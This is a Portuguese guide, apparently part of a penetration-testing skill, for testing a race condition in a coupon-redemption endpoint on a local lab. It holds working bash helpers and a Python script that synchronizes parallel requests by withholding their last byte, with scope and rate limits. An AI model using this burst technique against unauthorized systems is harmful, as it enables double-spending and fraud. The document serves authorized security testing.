# Race condition: envio sincronizado

Abra nos passos 2 a 9 do fluxo. Todo comando abaixo usa o endpoint, o item e a conta de teste nominais do contrato; o tamanho da rajada e o número de rodadas seguem os limites do passo 6 e do passo 9 do `SKILL.md` (regras e limites), e o próprio script recusa tamanho fora de 2 a 10. Cada rajada conta no "Limite de taxa". O endpoint de exemplo (`/resgatar`, `/saldo`, `/reset`) é o do laboratório local.

## Leitura de estado e reverso (passos 2, 5 e 10)

`LER` imprime o número que a corrida pode mudar, só por leitura. `REVERTER` é o reverso nominal do "Persistência e modificações" do contrato; no laboratório, `POST /reset`. Troque os dois pelos pedidos do alvo.

```bash
B=http://127.0.0.1:8099          # alvo em escopo; sem TLS neste exemplo
LER()      { curl -sS "$B/saldo" | python3 -c 'import json,sys;print(json.load(sys.stdin)["saldo"])'; }
REVERTER() { curl -sS -X POST -d '{}' "$B/reset" >/dev/null; }   # reverso nominal do contrato
```

## Controle sequencial (passo 4)

Rode antes da rajada, em ordem. O primeiro pedido deve ser aceito e o segundo recusado; o estado sobe uma vez só. Ao fim, reverta.

```bash
REVERTER; echo "antes=$(LER)"
curl -sS -X POST -d '{"cupom":"T1"}' -w ' status=%{http_code}\n' "$B/resgatar"    # esperado: aceito
curl -sS -X POST -d '{"cupom":"T1"}' -w ' status=%{http_code}\n' "$B/resgatar"    # esperado: recusado
echo "depois=$(LER)"; REVERTER
```

## Rajada com último byte retido (passos 6 a 8)

O script abre N conexões, envia cada pedido sem o último byte, espera todas ficarem prontas e libera o byte final junto. Salve como `rajada.py` do lado do testador. Só HTTP/1.1 sem TLS: para `https`, envolva o socket com `ssl.create_default_context().wrap_socket(s, server_hostname=host)`, que fica `não verificado`. O `MAX` é o teto do passo 6; o corpo é obrigatório porque o byte retido é o último dele.

```python
import socket,sys,threading,time
# uso: python3 rajada.py N HOST PORTA CAMINHO 'CORPO' [COOKIE]   (POST)
MAX=10   # teto do passo 6 do SKILL.md: recusa N maior
n,host,port,path,body=int(sys.argv[1]),sys.argv[2],int(sys.argv[3]),sys.argv[4],sys.argv[5].encode()
cookie=sys.argv[6] if len(sys.argv)>6 else ""
if not 1<n<=MAX or not body: sys.exit("N entre 2 e %d e corpo nao vazio"%MAX)
h="POST %s HTTP/1.1\r\nHost: %s:%d\r\nConnection: close\r\nContent-Type: application/json\r\nContent-Length: %d\r\n"%(path,host,port,len(body))
if cookie: h+="Cookie: %s\r\n"%cookie
req=(h+"\r\n").encode()+body
conns=[socket.create_connection((host,port),timeout=5) for _ in range(n)]   # conexões abertas antes
for c in conns: c.sendall(req[:-1])                                          # tudo menos o último byte
bar=threading.Barrier(n); res=[None]*n
def go(i):
    bar.wait(); conns[i].sendall(req[-1:])
    try:
        d=b""
        while True:
            x=conns[i].recv(4096)
            if not x: break
            d+=x
    except socket.timeout: pass
    res[i]=d.decode(errors="replace")
t=[threading.Thread(target=go,args=(i,)) for i in range(n)]
t0=time.time()
for x in t: x.start()
for x in t: x.join()
for i,r in enumerate(res):
    print(i,r.split("\r\n")[0],"|",r.split("\r\n\r\n",1)[-1][:80])
print("duracao_s=%.3f"%(time.time()-t0))
```

Para a segunda sessão do passo 7, passe o cookie de uma sessão por execução do script com N=2 e compare; cada login extra conta em "Tentativas de autenticação". O envio em pacote único de HTTP/2 está `não verificado`: exige ferramenta ou biblioteca que não estava no sistema de conferência.

## Série de rodadas (passo 9)

`ESPERADO` é o ganho de uma operação válida (no laboratório, 10 por resgate). A função reverte, lê, envia, lê, conta e espera a pausa entre rodadas (ajuste-a ao "Limite de taxa": cada rodada soma rajada, reverso e leituras); o corte de 5 a 10 rodadas e o de tamanho 2 a 10 estão na função e no script. Reverte de novo ao fim.

```bash
rodadas() {   # uso: rodadas N ESPERADO [RODADAS] [PAUSA_EM_SEGUNDOS]
  local n=$1 esp=$2 r=${3:-5} pausa=${4:-2} acertos=0 a d g st i
  { [ "$n" -ge 2 ] && [ "$n" -le 10 ] && [ "$r" -ge 5 ] && [ "$r" -le 10 ]; } || { echo "N de 2 a 10 e rodadas de 5 a 10"; return 1; }
  for i in $(seq "$r"); do
    REVERTER; a=$(LER)
    python3 rajada.py "$n" 127.0.0.1 8099 /resgatar '{"cupom":"T1"}' > "rodada_$i.txt"
    d=$(LER); g=$((d-a)); st=$(awk '$1 ~ /^[0-9]+$/ {printf "%s ",$3}' "rodada_$i.txt")
    [ "$g" -gt "$esp" ] && acertos=$((acertos+1))
    echo "rodada $i antes=$a depois=$d ganho=$g esperado=$esp respostas=$st"
    [ "$i" -lt "$r" ] && sleep "$pausa"
  done
  REVERTER; echo "reverso: estado=$(LER)"; echo "taxa_de_acerto=$acertos/$r"
}
rodadas 2 10 5 2    # começa em 2; só depois 5 e 10 se não houve ganho; pausa de 2 s entre rodadas
```

Guarde as linhas impressas e os `rodada_<i>.txt` no `log.md` do engajamento. Ganho acima do esperado numa rodada é o estado que prova a janela; as respostas sozinhas não provam.
